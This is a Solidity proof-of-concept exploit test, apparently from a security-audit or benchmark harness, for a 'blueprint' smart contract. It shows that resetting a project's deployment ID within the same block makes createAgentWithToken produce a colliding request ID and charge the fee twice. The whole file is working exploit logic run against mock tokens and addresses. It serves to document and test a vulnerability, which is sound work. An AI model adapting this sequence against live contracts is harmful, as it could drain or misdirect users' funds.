// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L09_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant FEE_WALLET = address(0xFEE);
    uint256 internal constant COST = 1;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);

        mockToken.mint(ATTACKER, COST * 10);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(ATTACKER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        uint256 balBefore = mockToken.balanceOf(ATTACKER);
        bytes32 zeroProject = bytes32(0);
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";

        vm.prank(ATTACKER);
        bytes32 req1 = blueprint.createAgentWithToken(
            zeroProject, proposal, address(0), url, address(mockToken)
        );

        // Reset projects[0].requestDeploymentID while keeping the same block.timestamp.
        vm.prank(ATTACKER);
        blueprint.createProjectIDAndProposalRequest(zeroProject, "rec", url);

        vm.prank(ATTACKER);
        bytes32 req2 = blueprint.createAgentWithToken(
            zeroProject, proposal, address(0), url, address(mockToken)
        );

        assertEq(req1, req2, "requestID collision");
        assertEq(mockToken.balanceOf(FEE_WALLET), COST * 2, "double fee paid");
        assertEq(mockToken.balanceOf(ATTACKER), balBefore - COST * 2, "attacker charged twice");
        assertEq(blueprint.getLatestDeploymentRequestID(ATTACKER), req1, "latest request overwritten");
    }
}
